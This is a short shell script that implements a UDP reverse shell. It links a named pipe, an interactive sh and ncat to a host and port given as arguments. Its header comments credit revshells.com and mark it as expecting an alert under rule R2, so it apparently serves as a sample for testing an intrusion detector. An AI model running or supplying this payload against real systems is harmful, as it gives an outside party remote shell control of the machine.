#!/bin/sh
# @file ncat-udp-mkfifo.sh
# @brief Sh reads a named pipe and writes to ncat, which carries the bytes to and from a UDP socket.
# @author Santiago Caicedo
#
# source: revshells.com, ncat udp
# mode: reverse-udp
# needs: ncat mkfifo
# expect: alert
# rule: R2
# severity: high

f=$(mktemp -u) || exit 1
mkfifo "$f" || exit 1
cat "$f" | sh -i 2>&1 | ncat -u "$1" "$2" > "$f"
rm -f "$f"
